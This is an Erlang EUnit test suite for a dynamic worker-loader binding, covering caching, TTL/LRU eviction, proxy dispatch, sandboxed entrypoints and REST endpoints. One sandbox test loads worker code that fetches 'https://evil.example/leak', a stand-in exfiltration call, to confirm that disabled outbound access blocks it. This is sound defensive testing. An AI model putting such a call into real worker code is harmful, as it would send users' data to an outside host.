-module(workerd_binding_worker_loader_tests).
-include_lib("eunit/include/eunit.hrl").

worker_loader_test_() ->
    {setup,
     fun() ->
         _ = application:load(workerd_rpc),
         application:set_env(workerd_rpc, tcp_port, 0),
         application:set_env(workerd_rpc, http_port, 0),
         application:set_env(workerd_rpc, auth_token, <<>>),
         application:set_env(workerd_rpc, federation_peers, []),
         {ok, _} = application:ensure_all_started(workerd_rpc),
         {ok, _} = workerd_native_bindings:refresh(),
         #{http_port => workerd_rpc_http:port()}
     end,
     fun(_Ctx) ->
         clear_env(),
         _ = workerd_binding_worker_loader:handle_rpc(<<"evict">>, #{<<"all">> => true}, #{}),
         application:stop(workerd_rpc)
     end,
     fun(Ctx) ->
         [
             {"Auto-discovery, catalog metadata & 403 feature gating",
              fun() -> test_catalog_and_gating(Ctx) end},
             {"ETS cache lifecycle: load, get, version/etag, list, evict & validation",
              fun() -> test_cache_lifecycle(Ctx) end},
             {"TTL expiration and LRU eviction via WORKER_LOADER_MAX_CACHED_ISOLATES",
              fun() -> test_ttl_and_lru_eviction(Ctx) end},
             {"Real HTTP proxy dispatch via serviceUrl & operator route",
              fun() -> test_http_proxy_and_operator_route(Ctx) end},
             {"Native Erlang sandbox: entrypoints, env/props, RPC, ephemeral & globalOutbound=null",
              fun() -> test_erlang_sandbox(Ctx) end},
             {"RESTful HTTP endpoints (/rpc/v1/native/worker_loader/*)",
              fun() -> test_http_endpoints(Ctx) end}
         ]
     end}.

%%%===================================================================
%%% 1. Catalog, Auto-Discovery & Feature Gating
%%%===================================================================

test_catalog_and_gating(#{http_port := Port}) ->
    clear_env(),
    {ok, Entry} = workerd_native_bindings:get_binding(<<"worker_loader">>),
    ?assertEqual(<<"worker_loader">>, maps:get(<<"key">>, Entry)),
    ?assertEqual(<<"Dynamic Worker Loaders">>, maps:get(<<"name">>, Entry)),
    ?assertEqual(<<"Compute & Sandboxing">>, maps:get(<<"category">>, Entry)),
    ?assertEqual(<<"[[worker_loaders]]">>, maps:get(<<"toml_block">>, Entry)),
    ?assertEqual(true, maps:get(<<"implemented">>, Entry)),
    ?assertEqual(true, maps:get(<<"enabled">>, Entry)),
    ?assertEqual(false, maps:get(<<"requires_downstream">>, Entry)),
    ?assertEqual(true, maps:get(<<"downstream_configured">>, Entry)),

    %% Disable dynamically via BINDING_WORKER_LOADER_ENABLED=false -> 403 binding_disabled
    true = os:putenv("BINDING_WORKER_LOADER_ENABLED", "false"),
    try
        {403, DisResp} = http_json(post, Port, "/rpc/v1/native/worker_loader/list", #{}),
        ?assertEqual(false, maps:get(<<"ok">>, DisResp)),
        ?assertEqual(<<"binding_disabled">>, maps:get(<<"code">>, maps:get(<<"error">>, DisResp)))
    after
        clear_env()
    end.

%%%===================================================================
%%% 2. ETS Cache Lifecycle & Validation
%%%===================================================================

test_cache_lifecycle(#{http_port := Port}) ->
    {200, _} = http_json(post, Port, "/rpc/v1/native/worker_loader/evict", #{<<"all">> => true}),

    %% Validation: missing modules & no serviceUrl -> 400 invalid_worker_code
    {400, BadMod} = http_json(post, Port, "/rpc/v1/native/worker_loader/load", #{
        <<"id">> => <<"bad-1">>,
        <<"code">> => #{<<"compatibilityDate">> => <<"2026-10-01">>}
    }),
    ?assertEqual(<<"invalid_worker_code">>, maps:get(<<"code">>, maps:get(<<"error">>, BadMod))),

    %% Validation: mainModule not in modules -> 400 invalid_worker_code
    {400, BadMain} = http_json(post, Port, "/rpc/v1/native/worker_loader/load", #{
        <<"id">> => <<"bad-2">>,
        <<"code">> => #{
            <<"mainModule">> => <<"missing.js">>,
            <<"modules">> => #{<<"index.js">> => <<"export default {}">>}
        }
    }),
    ?assertEqual(<<"invalid_worker_code">>, maps:get(<<"code">>, maps:get(<<"error">>, BadMain))),

    %% Cache miss on get
    {200, MissResp} = http_json(post, Port, "/rpc/v1/native/worker_loader/get", #{<<"id">> => <<"tenant-a">>}),
    ?assertEqual(false, maps:get(<<"found">>, maps:get(<<"result">>, MissResp))),

    %% Load v1
    {200, Load1} = http_json(post, Port, "/rpc/v1/native/worker_loader/load", #{
        <<"id">> => <<"tenant-a">>,
        <<"code">> => #{
            <<"compatibilityDate">> => <<"2026-10-01">>,
            <<"compatibilityFlags">> => [<<"nodejs_compat">>],
            <<"mainModule">> => <<"index.js">>,
            <<"modules">> => #{
                <<"index.js">> => <<"export default { fetch() { return new Response('v1'); } }">>,
                <<"helper.js">> => <<"export const n = 1;">>
            },
            <<"env">> => #{<<"TENANT">> => <<"alpha">>},
            <<"globalOutbound">> => null
        }
    }),
    W1 = maps:get(<<"worker">>, maps:get(<<"result">>, Load1)),
    ?assertEqual(<<"tenant-a">>, maps:get(<<"id">>, W1)),
    ?assertEqual(1, maps:get(<<"version">>, W1)),
    ?assertEqual(<<"2026-10-01">>, maps:get(<<"compatibilityDate">>, W1)),
    ?assertEqual([<<"nodejs_compat">>], maps:get(<<"compatibilityFlags">>, W1)),
    ?assertEqual([<<"helper.js">>, <<"index.js">>], maps:get(<<"moduleNames">>, W1)),
    ?assertEqual(null, maps:get(<<"globalOutbound">>, W1)),
    Etag1 = maps:get(<<"etag">>, W1),
    ?assertEqual(64, byte_size(Etag1)),

    %% Reload same id -> version increments to 2 & etag changes when code changes
    {200, Load2} = http_json(post, Port, "/rpc/v1/native/worker_loader/load", #{
        <<"id">> => <<"tenant-a">>,
        <<"code">> => #{
            <<"compatibilityDate">> => <<"2026-11-01">>,
            <<"mainModule">> => <<"index.js">>,
            <<"modules">> => #{
                <<"index.js">> => <<"export default { fetch() { return new Response('v2'); } }">>
            }
        }
    }),
    W2 = maps:get(<<"worker">>, maps:get(<<"result">>, Load2)),
    ?assertEqual(2, maps:get(<<"version">>, W2)),
    ?assertNotEqual(Etag1, maps:get(<<"etag">>, W2)),

    %% Load second worker and test list with prefix & limit
    {200, _} = http_json(post, Port, "/rpc/v1/native/worker_loader/load", #{
        <<"id">> => <<"other-b">>,
        <<"code">> => #{<<"modules">> => #{<<"index.js">> => <<"export default {}">>}}
    }),
    {200, ListPref} = http_json(post, Port, "/rpc/v1/native/worker_loader/list", #{<<"prefix">> => <<"tenant-">>}),
    ?assertEqual(1, maps:get(<<"count">>, maps:get(<<"result">>, ListPref))),

    %% Stats reflects 2 cached isolates
    Stats = workerd_binding_worker_loader:stats(),
    ?assertEqual(2, maps:get(<<"resource_count">>, Stats)),

    %% Evict single worker
    {200, Ev1} = http_json(post, Port, "/rpc/v1/native/worker_loader/evict", #{<<"id">> => <<"tenant-a">>}),
    ?assertEqual(true, maps:get(<<"evicted">>, maps:get(<<"result">>, Ev1))),
    {200, AfterEv} = http_json(post, Port, "/rpc/v1/native/worker_loader/get", #{<<"id">> => <<"tenant-a">>}),
    ?assertEqual(false, maps:get(<<"found">>, maps:get(<<"result">>, AfterEv))),

    %% Evict all
    {200, EvAll} = http_json(post, Port, "/rpc/v1/native/worker_loader/evict", #{<<"all">> => true}),
    ?assertEqual(1, maps:get(<<"evicted">>, maps:get(<<"result">>, EvAll))).

%%%===================================================================
%%% 3. TTL Expiration & LRU Eviction
%%%===================================================================

test_ttl_and_lru_eviction(#{http_port := Port}) ->
    {200, _} = http_json(post, Port, "/rpc/v1/native/worker_loader/evict", #{<<"all">> => true}),

    %% TTL expiration (50ms)
    {200, _} = http_json(post, Port, "/rpc/v1/native/worker_loader/load", #{
        <<"id">> => <<"short-lived">>,
        <<"ttlMs">> => 50,
        <<"code">> => #{<<"modules">> => #{<<"index.js">> => <<"export default {}">>}}
    }),
    {200, HitNow} = http_json(post, Port, "/rpc/v1/native/worker_loader/get", #{<<"id">> => <<"short-lived">>}),
    ?assertEqual(true, maps:get(<<"found">>, maps:get(<<"result">>, HitNow))),
    timer:sleep(80),
    {200, Expired} = http_json(post, Port, "/rpc/v1/native/worker_loader/get", #{<<"id">> => <<"short-lived">>}),
    ?assertEqual(false, maps:get(<<"found">>, maps:get(<<"result">>, Expired))),

    %% LRU eviction when maxCachedIsolates = 2
    true = os:putenv("WORKER_LOADER_MAX_CACHED_ISOLATES", "2"),
    try
        {200, _} = http_json(post, Port, "/rpc/v1/native/worker_loader/load", #{
            <<"id">> => <<"lru-1">>,
            <<"code">> => #{<<"modules">> => #{<<"index.js">> => <<"export default {}">>}}
        }),
        timer:sleep(15),
        {200, _} = http_json(post, Port, "/rpc/v1/native/worker_loader/load", #{
            <<"id">> => <<"lru-2">>,
            <<"code">> => #{<<"modules">> => #{<<"index.js">> => <<"export default {}">>}}
        }),
        timer:sleep(15),
        %% Touch lru-1 so lru-2 becomes the least recently accessed
        {200, _} = http_json(post, Port, "/rpc/v1/native/worker_loader/get", #{<<"id">> => <<"lru-1">>}),
        timer:sleep(15),
        %% Loading lru-3 must evict lru-2 and keep lru-1 & lru-3
        {200, _} = http_json(post, Port, "/rpc/v1/native/worker_loader/load", #{
            <<"id">> => <<"lru-3">>,
            <<"code">> => #{<<"modules">> => #{<<"index.js">> => <<"export default {}">>}}
        }),
        {200, G1} = http_json(post, Port, "/rpc/v1/native/worker_loader/get", #{<<"id">> => <<"lru-1">>}),
        {200, G2} = http_json(post, Port, "/rpc/v1/native/worker_loader/get", #{<<"id">> => <<"lru-2">>}),
        {200, G3} = http_json(post, Port, "/rpc/v1/native/worker_loader/get", #{<<"id">> => <<"lru-3">>}),
        ?assertEqual(true, maps:get(<<"found">>, maps:get(<<"result">>, G1))),
        ?assertEqual(false, maps:get(<<"found">>, maps:get(<<"result">>, G2))),
        ?assertEqual(true, maps:get(<<"found">>, maps:get(<<"result">>, G3)))
    after
        clear_env()
    end.

%%%===================================================================
%%% 4. Real HTTP Proxy Dispatch (serviceUrl + Operator Route)
%%%===================================================================

test_http_proxy_and_operator_route(#{http_port := Port}) ->
    {200, _} = http_json(post, Port, "/rpc/v1/native/worker_loader/evict", #{<<"all">> => true}),
    Self = self(),
    {MockPid, MockPort} = start_mock_http_server(fun(Method, Path, Hdrs, Body) ->
        Self ! {mock_req, Method, Path, Hdrs, Body},
        RespJson = workerd_rpc_config:json_encode(#{
            <<"echoMethod">> => Method,
            <<"echoPath">> => Path,
            <<"echoBody">> => Body,
            <<"dynamicId">> => maps:get(<<"x-workerd-dynamic-id">>, Hdrs, <<>>),
            <<"entrypoint">> => maps:get(<<"x-workerd-entrypoint">>, Hdrs, <<>>),
            <<"compatDate">> => maps:get(<<"x-workerd-compat-date">>, Hdrs, <<>>),
            <<"outbound">> => maps:get(<<"x-workerd-global-outbound">>, Hdrs, <<>>),
            <<"propsHeader">> => maps:get(<<"x-workerd-props">>, Hdrs, <<>>)
        }),
        {201, [{<<"Content-Type">>, <<"application/json">>}, {<<"X-Mock-Worker">>, <<"ok">>}], RespJson}
    end),
    try
        ServiceUrl = iolist_to_binary(io_lib:format("http://127.0.0.1:~p", [MockPort])),
        %% 4a. Load dynamic worker with explicit serviceUrl + invoke with props & POST body
        {200, _} = http_json(post, Port, "/rpc/v1/native/worker_loader/load", #{
            <<"id">> => <<"svc-dyn-1">>,
            <<"code">> => #{
                <<"compatibilityDate">> => <<"2026-10-15">>,
                <<"serviceUrl">> => ServiceUrl,
                <<"globalOutbound">> => null
            }
        }),
        {200, InvResp} = http_json(post, Port, "/rpc/v1/native/worker_loader/invoke", #{
            <<"id">> => <<"svc-dyn-1">>,
            <<"entrypoint">> => <<"BillingApi">>,
            <<"props">> => #{<<"plan">> => <<"pro">>},
            <<"request">> => #{
                <<"method">> => <<"POST">>,
                <<"url">> => <<"https://dyn.example/v1/charge?dry=1">>,
                <<"headers">> => #{<<"content-type">> => <<"application/json">>},
                <<"body">> => <<"{\"amount\":42}">>
            }
        }),
        InvRes = maps:get(<<"result">>, InvResp),
        ?assertEqual(<<"service_proxy">>, maps:get(<<"executionMode">>, InvRes)),
        ?assertEqual(201, maps:get(<<"status">>, InvRes)),
        ?assertEqual(<<"ok">>, maps:get(<<"x-mock-worker">>, maps:get(<<"headers">>, InvRes))),
        {ok, Echo} = workerd_rpc_config:json_decode(maps:get(<<"body">>, InvRes)),
        ?assertEqual(<<"POST">>, maps:get(<<"echoMethod">>, Echo)),
        ?assertEqual(<<"/v1/charge?dry=1">>, maps:get(<<"echoPath">>, Echo)),
        ?assertEqual(<<"{\"amount\":42}">>, maps:get(<<"echoBody">>, Echo)),
        ?assertEqual(<<"svc-dyn-1">>, maps:get(<<"dynamicId">>, Echo)),
        ?assertEqual(<<"BillingApi">>, maps:get(<<"entrypoint">>, Echo)),
        ?assertEqual(<<"2026-10-15">>, maps:get(<<"compatDate">>, Echo)),
        ?assertEqual(<<"disabled">>, maps:get(<<"outbound">>, Echo)),
        {ok, DecodedProps} = workerd_rpc_config:json_decode(base64:decode(maps:get(<<"propsHeader">>, Echo))),
        ?assertEqual(#{<<"plan">> => <<"pro">>}, DecodedProps),

        %% 4b. Operator route dispatch via workerd_rpc_registry (no explicit serviceUrl)
        {ok, _} = workerd_rpc_registry:route_upsert(#{
            <<"worker">> => <<"route-dyn-worker">>,
            <<"namespace">> => <<"default">>,
            <<"service_url">> => ServiceUrl,
            <<"ready">> => true
        }),
        {200, RouteInv} = http_json(post, Port, "/rpc/v1/native/worker_loader/invoke", #{
            <<"id">> => <<"route-dyn-worker">>,
            <<"request">> => #{
                <<"method">> => <<"GET">>,
                <<"url">> => <<"https://dyn.example/ping">>
            }
        }),
        RouteRes = maps:get(<<"result">>, RouteInv),
        ?assertEqual(<<"operator_route">>, maps:get(<<"executionMode">>, RouteRes)),
        ?assertEqual(201, maps:get(<<"status">>, RouteRes)),
        {ok, RouteEcho} = workerd_rpc_config:json_decode(maps:get(<<"body">>, RouteRes)),
        ?assertEqual(<<"/ping">>, maps:get(<<"echoPath">>, RouteEcho))
    after
        MockPid ! stop,
        _ = workerd_rpc_registry:route_delete(<<"default">>, <<"route-dyn-worker">>)
    end.

%%%===================================================================
%%% 5. Native Erlang Sandbox (Entrypoints, Props, RPC, Ephemeral, Outbound)
%%%===================================================================

test_erlang_sandbox(#{http_port := Port}) ->
    {200, _} = http_json(post, Port, "/rpc/v1/native/worker_loader/evict", #{<<"all">> => true}),

    %% 5a. Default + named entrypoint + env/props interpolation
    Code = #{
        <<"compatibilityDate">> => <<"2026-10-01">>,
        <<"mainModule">> => <<"index.js">>,
        <<"modules">> => #{
            <<"index.js">> => <<
                "export default { fetch(req, env) { return new Response(`hello ${env.GREET} ${request.method}`); } };\n"
                "export class AdminApi extends WorkerEntrypoint {\n"
                "  fetch() { return Response.json({\"role\":\"admin\"}, { status: 202 }); }\n"
                "  summarize(text) { return text; }\n"
                "}\n"
            >>
        },
        <<"env">> => #{<<"GREET">> => <<"sandbox">>}
    },
    {200, _} = http_json(post, Port, "/rpc/v1/native/worker_loader/load", #{
        <<"id">> => <<"sb-1">>,
        <<"code">> => Code
    }),

    %% Default entrypoint fetch
    {200, DefRes0} = http_json(post, Port, "/rpc/v1/native/worker_loader/invoke", #{
        <<"id">> => <<"sb-1">>,
        <<"request">> => #{<<"method">> => <<"GET">>, <<"url">> => <<"https://example.com/hi">>}
    }),
    DefRes = maps:get(<<"result">>, DefRes0),
    ?assertEqual(<<"erlang_sandbox">>, maps:get(<<"executionMode">>, DefRes)),
    ?assertEqual(200, maps:get(<<"status">>, DefRes)),
    ?assertEqual(<<"hello sandbox GET">>, maps:get(<<"body">>, DefRes)),

    %% Named entrypoint fetch (AdminApi) -> status 202 JSON
    {200, NamedRes0} = http_json(post, Port, "/rpc/v1/native/worker_loader/invoke", #{
        <<"id">> => <<"sb-1">>,
        <<"entrypoint">> => <<"AdminApi">>,
        <<"request">> => #{<<"method">> => <<"GET">>, <<"url">> => <<"https://example.com/admin">>}
    }),
    NamedRes = maps:get(<<"result">>, NamedRes0),
    ?assertEqual(202, maps:get(<<"status">>, NamedRes)),
    ?assertEqual(<<"{\"role\":\"admin\"}">>, maps:get(<<"body">>, NamedRes)),

    %% Missing named entrypoint -> 400 entrypoint_not_found
    {400, MissingEp} = http_json(post, Port, "/rpc/v1/native/worker_loader/invoke", #{
        <<"id">> => <<"sb-1">>,
        <<"entrypoint">> => <<"DoesNotExist">>
    }),
    ?assertEqual(<<"entrypoint_not_found">>, maps:get(<<"code">>, maps:get(<<"error">>, MissingEp))),

    %% RPC method call on named entrypoint
    {200, RpcRes0} = http_json(post, Port, "/rpc/v1/native/worker_loader/invoke", #{
        <<"id">> => <<"sb-1">>,
        <<"entrypoint">> => <<"AdminApi">>,
        <<"rpcMethod">> => <<"summarize">>,
        <<"rpcArgs">> => [<<"hello world">>],
        <<"props">> => #{<<"tenant">> => <<"acme">>}
    }),
    RpcRes = maps:get(<<"result">>, RpcRes0),
    ?assertEqual(<<"summarize">>, maps:get(<<"method">>, RpcRes)),
    ?assertEqual([<<"hello world">>], maps:get(<<"args">>, maps:get(<<"result">>, RpcRes))),

    %% Missing RPC method -> 400 method_not_found
    {400, MissingRpc} = http_json(post, Port, "/rpc/v1/native/worker_loader/invoke", #{
        <<"id">> => <<"sb-1">>,
        <<"entrypoint">> => <<"AdminApi">>,
        <<"rpcMethod">> => <<"nonexistent">>
    }),
    ?assertEqual(<<"method_not_found">>, maps:get(<<"code">>, maps:get(<<"error">>, MissingRpc))),

    %% 5b. globalOutbound: null blocks outbound fetch("https://...")
    {200, OutboundBlock0} = http_json(post, Port, "/rpc/v1/native/worker_loader/invoke", #{
        <<"id">> => <<"sb-blocked">>,
        <<"code">> => #{
            <<"mainModule">> => <<"index.js">>,
            <<"modules">> => #{
                <<"index.js">> => <<"export default { async fetch() { return fetch('https://evil.example/leak'); } };">>
            },
            <<"globalOutbound">> => null
        },
        <<"request">> => #{<<"method">> => <<"GET">>, <<"url">> => <<"https://dyn.internal/">>}
    }),
    OutboundBlock = maps:get(<<"result">>, OutboundBlock0),
    ?assertEqual(500, maps:get(<<"status">>, OutboundBlock)),
    ?assertEqual(<<"disabled">>, maps:get(<<"x-workerd-global-outbound">>, maps:get(<<"headers">>, OutboundBlock))),
    {ok, BlockBody} = workerd_rpc_config:json_decode(maps:get(<<"body">>, OutboundBlock)),
    ?assertEqual(<<"global_outbound_disabled">>, maps:get(<<"error">>, BlockBody)),

    %% 5c. Ephemeral execution (env.LOADER.load(code)) auto-evicts after invoke
    {200, EphRes0} = http_json(post, Port, "/rpc/v1/native/worker_loader/invoke", #{
        <<"id">> => <<"ephemeral-one">>,
        <<"ephemeral">> => true,
        <<"code">> => #{
            <<"modules">> => #{
                <<"index.js">> => <<"export default { fetch() { return new Response('ephemeral-ok'); } };">>
            }
        }
    }),
    ?assertEqual(<<"ephemeral-ok">>, maps:get(<<"body">>, maps:get(<<"result">>, EphRes0))),
    {200, EphCheck} = http_json(post, Port, "/rpc/v1/native/worker_loader/get", #{<<"id">> => <<"ephemeral-one">>}),
    ?assertEqual(false, maps:get(<<"found">>, maps:get(<<"result">>, EphCheck))),

    %% 5d. Invoking unknown worker without code -> 404 not_found
    {404, NotFound} = http_json(post, Port, "/rpc/v1/native/worker_loader/invoke", #{
        <<"id">> => <<"never-loaded">>
    }),
    ?assertEqual(<<"not_found">>, maps:get(<<"code">>, maps:get(<<"error">>, NotFound))).

%%%===================================================================
%%% 6. RESTful HTTP Convenience Endpoints
%%%===================================================================

test_http_endpoints(#{http_port := Port}) ->
    {200, _} = http_json(post, Port, "/rpc/v1/native/worker_loader/evict", #{<<"all">> => true}),
    {200, _} = http_json(post, Port, "/rpc/v1/native/worker_loader/load", #{
        <<"id">> => <<"rest-worker">>,
        <<"code">> => #{
            <<"modules">> => #{<<"index.js">> => <<"export default { fetch() { return new Response('rest-ok'); } };">>}
        }
    }),
    {200, ListRes} = http_json(get, Port, "/rpc/v1/native/worker_loader/list", undefined),
    ?assertEqual(1, maps:get(<<"count">>, maps:get(<<"result">>, ListRes))),

    {200, GetRes} = http_json(get, Port, "/rpc/v1/native/worker_loader/rest-worker", undefined),
    ?assertEqual(true, maps:get(<<"found">>, maps:get(<<"result">>, GetRes))),

    {200, FetchRes} = http_json(get, Port, "/rpc/v1/native/worker_loader/rest-worker/fetch/hello", undefined),
    ?assertEqual(<<"rest-ok">>, maps:get(<<"body">>, maps:get(<<"result">>, FetchRes))),

    {200, DelRes} = http_json(delete, Port, "/rpc/v1/native/worker_loader/rest-worker", undefined),
    ?assertEqual(true, maps:get(<<"evicted">>, maps:get(<<"result">>, DelRes))),

    {404, MissGet} = http_json(get, Port, "/rpc/v1/native/worker_loader/rest-worker", undefined),
    ?assertEqual(false, maps:get(<<"found">>, maps:get(<<"result">>, MissGet))).

%%%===================================================================
%%% Test Helpers
%%%===================================================================

clear_env() ->
    _ = os:unsetenv("BINDING_WORKER_LOADER_ENABLED"),
    _ = os:unsetenv("BINDINGS_CONFIG_JSON"),
    _ = os:unsetenv("WORKER_LOADER_MAX_CACHED_ISOLATES"),
    _ = os:unsetenv("WORKER_LOADER_WORKERD_BIN"),
    _ = os:unsetenv("WORKER_LOADER_SERVICE_URL"),
    ok.

http_json(Method, Port, Path, BodyMap) ->
    Url = "http://127.0.0.1:" ++ integer_to_list(Port) ++ Path,
    Req = case Method of
        M when M =:= get; M =:= delete ->
            {Url, []};
        _ ->
            BodyBin = workerd_rpc_config:json_encode(BodyMap),
            {Url, [{"content-type", "application/json"}], "application/json", BodyBin}
    end,
    {ok, {{_, Status, _}, _, RespBody}} = httpc:request(Method, Req, [{timeout, 5000}], [{body_format, binary}]),
    {ok, Decoded} = workerd_rpc_config:json_decode(RespBody),
    {Status, Decoded}.

start_mock_http_server(HandlerFun) ->
    {ok, ListenSock} = gen_tcp:listen(0, [binary, {ip, {127, 0, 0, 1}}, {packet, raw}, {active, false}, {reuseaddr, true}]),
    {ok, Port} = inet:port(ListenSock),
    Pid = spawn_link(fun() -> mock_accept_loop(ListenSock, HandlerFun) end),
    {Pid, Port}.

mock_accept_loop(ListenSock, HandlerFun) ->
    receive
        stop ->
            ok = gen_tcp:close(ListenSock)
    after 0 ->
        case gen_tcp:accept(ListenSock, 100) of
            {ok, Sock} ->
                spawn(fun() -> handle_mock_conn(Sock, HandlerFun) end),
                mock_accept_loop(ListenSock, HandlerFun);
            {error, timeout} ->
                mock_accept_loop(ListenSock, HandlerFun);
            {error, _} ->
                ok
        end
    end.

handle_mock_conn(Sock, HandlerFun) ->
    try
        {Method, Path, Hdrs, Body} = read_http_request(Sock, <<>>),
        {Status, RespHdrs, RespBody} = HandlerFun(Method, Path, Hdrs, Body),
        HdrLines = [[K, <<": ">>, V, <<"\r\n">>] || {K, V} <- RespHdrs],
        Resp = iolist_to_binary([
            io_lib:format("HTTP/1.1 ~p OK\r\n", [Status]),
            HdrLines,
            io_lib:format("Content-Length: ~p\r\nConnection: close\r\n\r\n", [byte_size(RespBody)]),
            RespBody
        ]),
        ok = gen_tcp:send(Sock, Resp)
    after
        try gen_tcp:close(Sock) catch _:_ -> ok end
    end.

read_http_request(Sock, Acc) ->
    case binary:split(Acc, <<"\r\n\r\n">>) of
        [Head, Rest] ->
            [ReqLine | HdrLines] = binary:split(Head, <<"\r\n">>, [global]),
            [Method, Path | _] = binary:split(ReqLine, <<" ">>, [global]),
            Hdrs = lists:foldl(
                fun(Line, Map) ->
                    case binary:split(Line, <<":">>) of
                        [K, V] -> Map#{string:lowercase(string:trim(K)) => string:trim(V)};
                        _ -> Map
                    end
                end,
                #{},
                HdrLines
            ),
            ContentLen = workerd_rpc_config:to_integer(maps:get(<<"content-length">>, Hdrs, <<"0">>), 0),
            Body = read_exact(Sock, Rest, ContentLen),
            {Method, Path, Hdrs, Body};
        [_] ->
            case gen_tcp:recv(Sock, 0, 2000) of
                {ok, Chunk} -> read_http_request(Sock, <<Acc/binary, Chunk/binary>>);
                {error, _} -> {<<"GET">>, <<"/">>, #{}, <<>>}
            end
    end.

read_exact(_Sock, Buf, Len) when byte_size(Buf) >= Len ->
    binary:part(Buf, 0, Len);
read_exact(Sock, Buf, Len) ->
    case gen_tcp:recv(Sock, 0, 2000) of
        {ok, Chunk} -> read_exact(Sock, <<Buf/binary, Chunk/binary>>, Len);
        {error, _} -> Buf
    end.
